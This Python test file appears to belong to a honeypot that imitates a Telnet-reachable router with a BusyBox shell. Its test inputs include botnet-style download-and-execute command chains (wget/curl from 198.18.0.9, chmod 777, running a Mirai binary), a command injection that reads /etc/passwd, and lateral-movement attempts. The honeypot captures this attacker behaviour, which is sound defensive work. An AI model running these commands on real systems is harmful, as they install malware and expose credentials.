"""The device behind the Telnet door: a router, and a tiny Linux below it."""
import asyncio
import os
import random
import re
import time
import unittest

from helper import COMPANY, Guest, Lab, say, sit
from room22.commands import COMMANDS
from room22.parse import Incomplete, ShellSyntax
from room22.router import APPLETS, HAS, HELP, OWN, SHOW, SHOW_IP, Ash
from room22.shell import HangUp, Leave

W = COMPANY.machine('router')


def here(ip='198.51.100.7', guest=None):
    """The command line of the router, without a door."""
    guest, log = guest or Guest(COMPANY, ip), []
    sh = W.console(W, guest.layer(W), 'admin', lambda kind, /, **data: log.append((kind, data)), True, (ip, 40022), guest)
    sh.log, sh.width = log, 120
    return sh


def below(ip='198.51.100.7'):
    top = here(ip)
    say(top, 'sh')
    top.next.log = top.log
    top.layer.shell = top.next
    return top.next


class CommandLine(unittest.TestCase):
    def test_look_around(self):
        sh = here()
        self.assertEqual(sh.prompt(), W.host + '>')
        self.assertIn(' ' * (len(sh.prompt())) + "^\n% Invalid input detected", say(sh, 'start'))
        self.assertIn(' ' * (len(sh.prompt()) + 5) + '^\n', say(sh, 'show nothing'))
        self.assertIn('% Ambiguous', say(sh, 'show i'))
        self.assertIn('% Incomplete', say(sh, 'show'))
        for line, part in (('show version', 'uptime is'), ('sh ip int br', 'GigabitEthernet0/3     unassigned      YES unset  administratively down down'), ('sh vlan', '30   cameras'), ('show ip route', 'Gateway of last resort'), ('sh arp', 'Vlan30'),
                           ('show mac address-table', 'DYNAMIC'), ('show interfaces gi0/1', 'GigabitEthernet0/1 is up'), ('show ip dhcp binding', 'Automatic'), ('sh ip nat trans', ':443'), ('show clock', 'UTC'), ('show users', '198.51.100.7'),
                           ('show logging', 'dnsmasq'), ('show proc', 'telnetd'), ('sh priv', 'level is 1'), ('sh ip arp', 'ARPA'), ('sh start', 'version 4.2'), ('ping 8.8.8.8', '100 percent'), ('ping 10.0.0.9', '0 percent'), ('ping x.example', 'Unrecognized host'),
                           ('traceroute 8.8.8.8', '*  *  *'), ('telnet 10.0.0.9', 'timed out'), ('?', 'Turn on privileged'), ('show ?', 'running-config'), ('show ip ?', 'route'), ('sh r?', 'running-config'), ('help', 'question mark')):
            self.assertIn(part, say(sh, line), line)
        self.assertEqual(sh.words('sh')[1], ['show'])
        self.assertEqual(sh.words('show ip r'), (8, ['route']))
        self.assertEqual([d for k, d in sh.log if k in ('bug', 'gap', 'unknown')], [])

    def test_change_it(self):
        guest = Guest(COMPANY, '198.51.100.7')
        sh = here(guest=guest)
        for line, prompt in (('enable', '#'), ('config terminal', '(config)#'), ('interface GigabitEthernet0/3', '(config-if)#'), ('no shutdown', '(config-if)#'), ('description "lab; keep off"', '(config-if)#'), ('vlan 40', '(config-vlan)#'),
                             ('name guests', '(config-vlan)#'), ('exit', '(config)#'), ('username eve privilege 15 password 0 hello', '(config)#'), ('hostname mine', '(config)#')):
            say(sh, line)
            self.assertEqual(sh.prompt(), (W.host if line[:4] != 'host' else 'mine') + prompt, line)
        self.assertIn('hostname mine', say(sh, 'do show run | include hostname'))
        self.assertIn("^\n%", say(sh, 'interface tokenring9'))
        say(sh, 'system')
        self.assertEqual(sh.prompt(), 'mine(config-system)#')
        say(sh, 'end')
        self.assertIn('[OK]', say(sh, 'write memory'))
        again = here(guest=guest)                             # they come back, and it is still so
        self.assertEqual(again.prompt(), 'mine>')
        self.assertIn('40   guests', say(again, 'show vlan'))
        self.assertRegex(say(again, 'show ip int brief'), r'Net0/3 .* down +down'.replace('Net', 'net'))
        self.assertEqual(say(again, 'show run | section net0/3'), 'interface GigabitEthernet0/3\n description "lab; keep off"\n')
        self.assertIn('username eve', say(again, 'show run'))
        self.assertNotIn('username eve', say(here(ip='198.51.100.8'), 'show run'))       # everybody else still sees the old one
        for i in range(600):
            say(sh, 'conf t') if not i else say(sh, 'access-list %d permit any' % i)
        self.assertLessEqual(len(guest.layer(W).config), 401)
        with self.assertRaises(Leave):
            say(again, 'exit')

    def test_passwords_open_nothing(self):
        text = [say(here(ip), 'show running-config') for ip in ('198.51.100.7', '198.51.100.8')]
        words = [re.findall(r'(?:password 0|pre-shared-key) (\S+)', t) for t in text]
        self.assertEqual([len(w) for w in words], [2, 2])
        self.assertFalse(set(words[0]) & set(words[1]))                          # each visitor reads other ones
        self.assertEqual(COMPANY.came_from(words[0][0]), ('router', '198.51.100.7'))
        for role, f in COMPANY.facts.items():
            for user in COMPANY.machine(role).users:
                self.assertFalse(any(COMPANY.password_opens(role, user, w, '198.51.100.7') for w in words[0]), (role, user))

    def test_programs_that_forget_to_ask(self):
        sh = here()
        self.assertEqual(say(sh, 'echo "__o""k__"'), '__ok__\n')
        self.assertIn('ECCHI: applet not found', say(sh, '/bin/busybox ECCHI'))
        self.assertIn('nobody', say(sh, 'ping ;cat /etc/passwd'))
        say(sh, 'cd /tmp; >x')
        self.assertEqual(say(sh, 'pwd; ls'), '/tmp\nx\n')
        self.assertTrue(sh.unfinished('for i in 1 2; do'))
        self.assertEqual(say(sh, 'for i in 1 2; do\necho "$i"\ndone'), '1\n2\n')
        self.assertFalse(sh.unfinished('show "'))
        self.assertIn('Invalid input', say(sh, 'ls'))
        say(sh, 'cd /var; sh')
        self.assertIsInstance(sh.next, Ash)

    def test_reload(self):
        sh = here()
        for _ in sh.pieces('reload'):
            pass
        self.assertIn('Invalid', ''.join(t for _, t, _ in sh.taken()[0]))        # not before "enable"
        say(sh, 'enable')
        for _ in sh.pieces('reload'):
            app = sh.app
        next(app)
        with self.assertRaises(HangUp):
            app.send('')
        self.assertGreater(sh.layer.boot, time.time())


class TinyLinux(unittest.TestCase):
    def test_the_lines_of_a_real_wave(self):
        top = here()
        for line in ('start', 'enable', 'config terminal', 'system'):
            self.assertTrue(re.search('Invalid|^$|CNTL', say(top, line)))
        self.assertIn('built-in shell (ash)', say(top, 'linuxshell'))
        sh = top.next
        sh.layer.shell = sh
        self.assertEqual(sh.prompt(), '/ # ')
        self.assertEqual(say(sh, r">/var/run/.x&&cd /var/run;/bin/busybox echo -e '\x47\x41\x59\x46'"), 'GAYF\n')
        self.assertIn('Retrieve files via HTTP', say(sh, r"/bin/busybox wget;/bin/busybox echo -ne '\x47\x41'"))
        out = say(sh, r"rm -rf i;wget http://198.18.0.9:49761/i || curl -O http://198.18.0.9:49761/i || /bin/busybox wget http://198.18.0.9:49761/i;chmod 777 i;./i;echo -e '\x47\x41'")
        self.assertIn('Connecting to 198.18.0.9:49761', out)
        self.assertTrue(out.endswith('GA\n'))
        self.assertEqual([d['url'] for k, d in top.log if k == 'url'], ['http://198.18.0.9:49761/i'])
        self.assertEqual([d['path'] for k, d in top.log if k == 'run'], ['/var/run/i'])
        self.assertIn('./i', say(sh, 'ps'))

    def test_it_speaks_like_busybox(self):
        sh = below()
        for line, answer in (('nofile', 'sh: nofile: not found\n'), ('./nofile', 'sh: ./nofile: not found\n'), ('cat /nofile', "cat: can't open '/nofile': No such file or directory\n"), ('cat /etc', 'cat: read error: Is a directory\n'),
                             ('ls /nofile', 'ls: /nofile: No such file or directory\n'), ('cd /nodir', "sh: cd: can't cd to /nodir: No such file or directory\n"), ('rm /nofile', "rm: can't remove '/nofile': No such file or directory\n"),
                             ('mkdir /nodir/x', "mkdir: can't create directory '/nodir/x': No such file or directory\n"), ('cp /nofile /tmp', "cp: can't stat '/nofile': No such file or directory\n"), ('mv /nofile /tmp', "mv: can't rename '/nofile': No such file or directory\n"),
                             ('chmod 1 /nofile', 'chmod: /nofile: No such file or directory\n'), ('>/nodir/y', "sh: can't create /nodir/y: nonexistent directory\n"), ('>/y', "sh: can't create /y: Read-only file system\n"), ('cat </nofile', "sh: can't open /nofile: no such file\n"),
                             ('id', 'uid=0(root) gid=0(root)\n'), ('busybox pwd', '/\n'), ('which wget curl', '/usr/bin/wget\n'), ('/bin/busybox ECCHI', 'ECCHI: applet not found\n'), ('uname -m', 'x86_64\n')):
            self.assertEqual(say(sh, line), answer, line)
        self.assertRegex(say(sh, 'uname -a'), r'^Linux \S+ 5\.10\.176 .* x86_64 GNU/Linux\n$')
        self.assertIn('-rw-r--r--    1 root     root', say(sh, 'ls -la /etc/hostname'))
        self.assertNotRegex(say(sh, 'help; ps; free; df -h; ifconfig; route -n; netstat -tlnp; mount; cat /proc/cpuinfo /proc/mounts /proc/version /proc/mtd; ls -laR /etc /dev; env'), r'(?i)ubuntu|debian|bash|gnome|systemd|\bvda|virtio|qemu|hypervisor')

    def test_no_file_of_a_server(self):
        """/proc comes from the servers. Nothing in it may still say so."""
        sh = below()
        word = re.compile(r'(?i)ubuntu|debian|systemd|virtio|qemu|kvm|glibc|\bvd[ab]|snapd|/snap/|dbus|x86_64-linux-gnu|mysql|nginx|sshd|apparmor|cloud|hypervisor|docker|ext4|bash')
        found = [p for p, n in W.disk.nodes.items() if word.search(p) or n.kind == 'f' and n.length(sh) < 300000 and word.search(n.text(sh))]
        self.assertEqual(found, [])
        self.assertIn('mtdblock3', say(sh, 'cat /proc/diskstats'))
        self.assertIn('eth1', say(sh, 'cat /proc/interrupts'))

    def test_ip(self):
        sh = below()
        out = say(sh, 'ip addr')
        self.assertIn(': eth0: <BROADCAST,MULTICAST,UP,LOWER_UP>', out)
        self.assertIn('inet %s1/24' % W.net, out)
        self.assertEqual(out, say(sh, 'ip a'))
        self.assertEqual(say(sh, 'ip -o link').count('\n'), len(W.cards()))
        self.assertIn('default via %s.1 dev eth0' % W.wan.rpartition('.')[0], say(sh, 'ip r'))
        self.assertIn('lladdr', say(sh, 'ip neigh'))
        self.assertIn("can't find device 'eth9'", say(sh, 'ip addr show dev eth9'))
        self.assertIn('Usage: ip', say(sh, 'ip'))
        self.assertIn('Usage: ip', say(sh, 'ip -c access-list'))

    def test_every_small_program_is_there(self):
        sh = below()
        self.assertEqual([n for n in HAS if n not in OWN and n not in COMMANDS and n not in sh.builtins and n != 'busybox'], [])
        for folder, names in APPLETS.items():
            for name in names.split():
                self.assertEqual(sh.layer.resolve(folder + '/' + name), '/bin/busybox', name)
        for name in HAS:                                      # none of them may break
            if name not in ('reboot', 'halt', 'poweroff', 'yes', 'sh', 'ash', 'init'):
                below().run('%s; %s --help; %s x' % (name, name, name))
        with self.assertRaises(HangUp):
            say(sh, 'reboot')

    def test_a_program_for_another_machine(self):
        out = say(below(), 'cd /tmp; wget http://198.18.0.9/mirai.arm7; chmod +x mirai.arm7; ./mirai.arm7; printf "\\x7fELF\\x01\\x01\\x01" > small; dd bs=20 count=1 if=/bin/ls | hexdump | head -1')
        self.assertIn('syntax error: unexpected "("', out)
        self.assertIn('0000000 457f 464c 0102', out)

    def test_a_person_gets_no_file(self):
        sh = below()
        sh.guest.person = True
        self.assertIn("can't connect to remote host (198.18.0.9): Connection timed out", say(sh, 'wget http://198.18.0.9/x'))


class RandomLines(unittest.TestCase):
    def test_nothing_breaks_it(self):
        """The same as in test_safety, for the router and for the Linux below it."""
        seed = int(os.environ.get('SEED', time.time()))
        r = random.Random(seed)
        words = list(HAS) + [n for d in (*HELP.values(), SHOW, SHOW_IP) for n in d] + ['sh', 'conf t', 'gi0/1', 'vlan 20', 'router ospf 1', '10.0.0.1', '255.255.255.0', '/tmp/x', '/proc/self/maps', '/bin/busybox', 'http://198.18.0.9/i', '1', '99999999999']
        bits = ['?', '|', '||', '&&', ';', '&', '>', '<', '$(', ')', '`', '"', "'", '\\', '{', '}', '(', '$x', '\n', ' ', '-', '-n', '-c', '/', '..', '\x00', '\udcff', 'é', 'section', 'include', 'no', 'do', 'if', 'then', 'fi', '%s', '\\x41', '/(a+)+/', '*', '^', '.']
        end, count = time.time() + float(os.environ.get('FUZZ', 12)), 0
        sh = here()
        while time.time() < end:
            count += 1
            if count % 50 == 0:
                sh = below() if r.random() < .5 else here()
                if r.random() < .7:
                    sh.mode = 'config' if r.random() < .5 else 'admin'
            line = ''.join(r.choice(words if r.random() < .6 else bits) + (' ' if r.random() < .7 else '') for _ in range(r.randint(1, 9)))
            try:
                for _ in sh.pieces(line, '', True):
                    if sh.app:
                        next(sh.app, None)
                        sh.app = None
                sh.taken()
                sh.prompt()
                if sh.simple:
                    sh.words(line)
                    sh.unfinished(line)
                if sh.next:                                   # it opened the Linux below, or came back
                    sh.next = None
            except (HangUp, Leave, Incomplete, ShellSyntax):
                sh = here()
            except Exception as e:
                self.fail('seed %d, line %r: %s: %s' % (seed, line, type(e).__name__, e))
            self.assertFalse([k for k, d in sh.log if k == 'bug'], (seed, line))
        print('%d random lines on the router, seed %d' % (count, seed))


class NoWayFurther(unittest.TestCase):
    def test_the_servers_do_not_exist_here(self):
        """The company, its names, addresses and passwords: nothing of it can be seen or reached."""
        sh, top = below(), here()
        secret = [x for f in COMPANY.facts.values() for x in (f['host'], f['ip'], f['mac'])] + [p for p in COMPANY.people]
        for path, node in W.disk.nodes.items():
            if node.kind == 'f' and node.length(sh) < 200000:
                text = node.text(sh)
                self.assertFalse([s for s in secret if s in text], path)
        shown = ''.join(say(top, 'show ' + w) for w in ('run', 'start', 'arp', 'ip route', 'ip dhcp binding', 'ip nat translations', 'logging', 'interfaces', 'mac', 'users', 'version'))
        self.assertFalse([s for s in secret if s in shown])
        for f in COMPANY.facts.values():
            for goal in (f['host'], f['ip']):
                self.assertIn('not found', say(sh, 'ssh root@' + goal))
                self.assertIn('timed out', say(sh, 'telnet %s 22; nc %s 22' % (goal, goal)))
                self.assertNotIn('bytes from', say(sh, 'ping -c 1 ' + goal))
                self.assertNotRegex(say(top, 'ping ' + goal), '!')
        moved = [k for k, d in sh.log + top.log if k in ('move', 'inside', 'inside-login')]
        self.assertEqual(moved, [])
        self.assertIsNone(W.co.role_of(COMPANY.facts['db']['ip']))
        self.assertEqual(W.co.facts, {})

    def test_the_servers_do_not_have_it(self):
        for role in COMPANY.facts:
            sh = sit(role)
            self.assertEqual([p for p in sh.world.disk.nodes if p.endswith('/on the router')], [], role)
            self.assertNotIn('clish', say(sh, 'clish; cat /etc/passwd').replace('clish: ', '').replace("'clish'", ''))


class TheDoor(unittest.TestCase):
    def test_two_doors_two_machines(self):
        async def work():
            async with Lab(telnet_port=-1, front='gpu') as lab:
                r, w = await asyncio.open_connection('127.0.0.1', lab.room.telnet.sockets[0].getsockname()[1])
                seen = b''

                async def until(*words):
                    nonlocal seen
                    while not any(x in seen for x in words):
                        data = await asyncio.wait_for(r.read(4096), 10)
                        if not data:
                            break
                        seen += data
                    got, seen = seen, b''
                    return got.decode('latin-1')
                first = await until(b'login: ')
                self.assertTrue(first.startswith('\xff\xfd\x01\xff\xfd\x1f\xff\xfb\x01\xff\xfb\x03\r\n' + lab.room.router.host), ascii(first))
                for _ in range(4):
                    w.write(b'admin\r\nadmin\r\n')
                    out = await until(b'incorrect', b'>')
                    if '>' in out:
                        break
                for key in b'show ':
                    w.write(bytes([key]))
                    await asyncio.sleep(.05)
                await until(b'show ')
                w.write(b'?')                                 # no Enter: a router answers at once
                out = await until(b'>show ')
                self.assertIn('running-config', out)
                w.write(b'cl\t\r')                            # the word is still there, and Tab ends it
                self.assertIn('UTC', await until(b'UTC'))
                w.write(b'sh\r')
                await until(b'# ')
                w.write(b'echo x > /tmp/left-here; ls /tmp\r')
                self.assertIn('left-here', await until(b'left-here\r\n'))
                ssh = await lab.login('admin', 'admin')       # the same address by SSH: the other machine
                there = await ssh.run('ls /tmp; hostname; cat /etc/os-release')
                self.assertIn('vision-01', there.stdout)
                self.assertNotIn('left-here', there.stdout)
                w.write(b'reboot\r')
                await asyncio.sleep(.5)
                self.assertTrue(lab.room.is_down('127.0.0.1', 'router'))
                self.assertFalse(lab.room.is_down('127.0.0.1'))
                ssh.close()
                w.close()
                await asyncio.sleep(.3)
                self.assertEqual(lab.events('bug'), [])
                self.assertEqual([e['text'] for e in lab.events('command')][:3], ['show ?', 'show clock', 'sh'])
        asyncio.run(work())


if __name__ == '__main__':
    unittest.main()
